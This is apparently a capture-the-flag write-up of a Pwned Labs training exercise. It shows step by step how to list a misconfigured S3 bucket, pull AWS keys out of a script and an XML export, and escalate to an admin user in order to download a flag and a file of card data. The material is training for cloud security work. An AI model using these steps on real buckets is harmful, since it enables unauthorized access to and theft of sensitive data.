---
title: "Pwned Labs - AWS S3 Enumeration Basics"
date: 2026-12-11 22:42:45 +0800
categories: [Security Labs, Pwned Labs, Hack Smarter]
tags: [AWS]
---
# AWS S3 Enumeration Basics

## Introduction

> This lab is originated from [Pwned Labs](https://app.pwnedlabs.io/labs/aws-s3-enumeration-basics), and included as a part of the HackSmarter Introduction to AWS Pentesting course.
{: .prompt-tip }

### Scope

I was given the following link.

```bash
http://dev.huge-logistics.com
```

## Accessing the Web

It is hosting the home page of Huge Logistics.

![image.png](assets/images/AWS_S3_Enumeration_Basics/image.png)

If we view the source, we can see the website is hosted on S3.

![image.png](assets/images/AWS_S3_Enumeration_Basics/image%201.png)

You can also try to submit the estimate cost form, which will resulted in Status 405, with the object resource type.

![image.png](assets/images/AWS_S3_Enumeration_Basics/image%202.png)

With the bucket name `dev.huge-logistics.com`, we can start the S3 Enumeration.

## Compromising `pam-test` (Keys found in `shared` bucket)

We can first use the `s3 ls` command to list out the available S3 buckets.

```bash
└─$ aws s3 ls s3://dev.huge-logistics.com
                           PRE admin/
                           PRE migration-files/
                           PRE shared/
                           PRE static/
2023-10-17 01:00:47       5347 index.html
```

We now know there are a total of 4 buckets. We can enumerate each of them.

```bash
└─$ aws s3 ls s3://dev.huge-logistics.com/admin/

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListObjectsV2 operation: Access Denied

└─$ aws s3 ls s3://dev.huge-logistics.com/migration-files/

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListObjectsV2 operation: Access Denied

└─$ aws s3 ls s3://dev.huge-logistics.com/shared/
2023-10-16 23:08:33          0 
2026-06-20 06:23:43       1877 hl_migration_project.zip

└─$ aws s3 ls s3://dev.huge-logistics.com/static/
2023-10-16 23:08:26          0 
2023-10-17 00:52:30      54451 logo.png
2023-10-17 00:52:30        183 script.js
2023-10-17 00:52:31       9259 style.css
```

Currently, we can only list the `static` and `shared` buckets.

The `static` buckets only store fore static resources required to render the page.

But the ZIP file under `shared` might contain credentials or sensitive data.

We can retrieve (or copy) the file use `s3 cp`, and store it under the current directory (`.`).

```bash
└─$ aws s3 cp s3://dev.huge-logistics.com/shared/hl_migration_project.zip .                                                                                                                                                        
download: s3://dev.huge-logistics.com/shared/hl_migration_project.zip to ./hl_migration_project.zip
```

There is a PowerShell Script file within the script.

```bash
└─$ unzip hl_migration_project.zip                                                                                                                                                                                                          
Archive:  hl_migration_project.zip
  inflating: migrate_secrets.ps1     
  inflating: __MACOSX/._migrate_secrets.ps1
```

And there is a pair of AWS keys within it!

```bash
└─$ cat migrate_secrets.ps1                                                                                                                                                                                                                 
# AWS Configuration
$accessKey = "xxxxxxxxxxxxxxxxxxxxxxx"
$secretKey = "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"
$region = "us-east-1"

...
```

With the keys, we can create a new profile.

```bash
└─$ aws configure --profile pwned_lab

Tip: You can deliver temporary credentials to the AWS CLI using your AWS Console session by running the command 'aws login'.

AWS Access Key ID [None]: xxxxxxxxxxxxxxxxxxxxxxx
AWS Secret Access Key [None]: xxxxxxxxxxxxxxxxxxxxxxxxx
Default region name [None]: us-east-1
Default output format [None]: json
```

And when we retrieve our identity using `sts get-caller-identity`, we found that we are `pam-test`.

```bash
└─$ aws sts get-caller-identity --profile pwned_lab                                                                                                                                                                                         
{
    "UserId": "AIDA3SFMDAPOYPM3X2TB7",
    "Account": "794929857501",
    "Arn": "arn:aws:iam::794929857501:user/pam-test"
}
```

---

## Compromising `it-admin` (Keys found in `test-export.xml`)

With the profile ready, we can try to enumerate the `admin` bucket again.

```bash
$ aws s3 ls s3://dev.huge-logistics.com/admin/ --profile pwned_lab
2023-10-16 23:08:38          0 
2024-12-02 22:57:44         32 flag.txt
2023-10-17 04:24:07       2425 website_transactions_export.csv
```

We are able to scan it, with the `flag.txt` and a transaction CSV file. However, we are unable to obtain them for now.

```bash
└─$ aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt . --profile pwned_lab                                                                                                                                                              
fatal error: An error occurred (403) when calling the HeadObject operation: Forbidden

└─$ aws s3 cp s3://dev.huge-logistics.com/admin/website_transactions_export.csv . --profile pwned_lab
fatal error: An error occurred (403) when calling the HeadObject operation: Forbidden
```

We can try to enumerate the `migration-files` bucket this time.

```bash
└─$ aws s3 ls s3://dev.huge-logistics.com/migration-files/ --profile pwned_lab                                                                                                                                       
2023-10-16 23:08:47          0 
2023-10-16 23:09:26    1833646 AWS Secrets Manager Migration - Discovery & Design.pdf
2023-10-16 23:09:25    1407180 AWS Secrets Manager Migration - Implementation.pdf
2023-10-16 23:09:27       1853 migrate_secrets.ps1
2026-01-31 03:53:58       2494 test-export.xml
```

We found there is another PowerShell Script and an export XML. This time, we can obtain both of them.

```bash
└─$ aws s3 cp s3://dev.huge-logistics.com/migration-files/migrate_secrets.ps1 . --profile pwned_lab
download: s3://dev.huge-logistics.com/migration-files/migrate_secrets.ps1 to ./migrate_secrets.ps1

└─$ aws s3 cp s3://dev.huge-logistics.com/migration-files/test-export.xml . --profile pwned_lab
download: s3://dev.huge-logistics.com/migration-files/test-export.xml to ./test-export.xml

```

I realize that the name `migrate_secrets.ps1` has already appeared in the `shared` buckets. I tried the credentials anyways and they are invalid.

```bash
└─$ aws sts get-caller-identity --profile pwned_lab1

aws: [ERROR]: An error occurred (InvalidClientTokenId) when calling the GetCallerIdentity operation: The security token included in the request is invalid.
```

The `test-export.xml` on the other hand contains many sensitive credentials, including Oracle Database, HP Server, and **AWS Production Credentials.**

```bash
    <!-- AWS Production Credentials -->
    <CredentialEntry>
        <ServiceType>AWS IT Admin</ServiceType>
        <AccountID>794929857501</AccountID>
        <AccessKeyID>xxxxxxxxxxxxxxxxxxxxxxxx</AccessKeyID>
        <SecretAccessKey>xxxxxxxxxxxxxxxxxxxxxxxxxxxxx</SecretAccessKey>
        <Notes>AWS credentials for production workloads. Do not share these keys outside of the organization.</Notes>
    </CredentialEntry>
```

With these, we can create yet another profile.

```bash
└─$ aws configure --profile pwned_lab_admin

Tip: You can deliver temporary credentials to the AWS CLI using your AWS Console session by running the command 'aws login'.

AWS Access Key ID [None]: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
AWS Secret Access Key [None]: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
Default region name [None]: us-east-1
Default output format [None]: json
```

Now we are `it-admin`.

```bash
└─$ aws sts get-caller-identity --profile pwned_lab_admin
{
    "UserId": "AIDA3SFMDAPOWKM6ICH4K",
    "Account": "794929857501",
    "Arn": "arn:aws:iam::794929857501:user/it-admin"
}
```

---

## Obtaining the flag and Sensitive Transaction Records

What is left is the `admin` bucket, we are now able to access to the objects with `it-admin`.

```bash
└─$ aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt . --profile pwned_lab_admin
download: s3://dev.huge-logistics.com/admin/flag.txt to ./flag.txt

└─$ aws s3 cp s3://dev.huge-logistics.com/admin/website_transactions_export.csv .  --profile pwned_lab_admin
download: s3://dev.huge-logistics.com/admin/website_transactions_export.csv to ./website_transactions_export.csv
```

In the export CSV, it records the sensitive information including credit card number, username, and password!

```bash
─$ head -n1  website_transactions_export.csv                                                                                                                                                                                               
network,credit_card_number,cvv,expiry_date,card_holder_name,validation,username,password,ip_address
```

The lab concludes with the flag and the sensitive records.
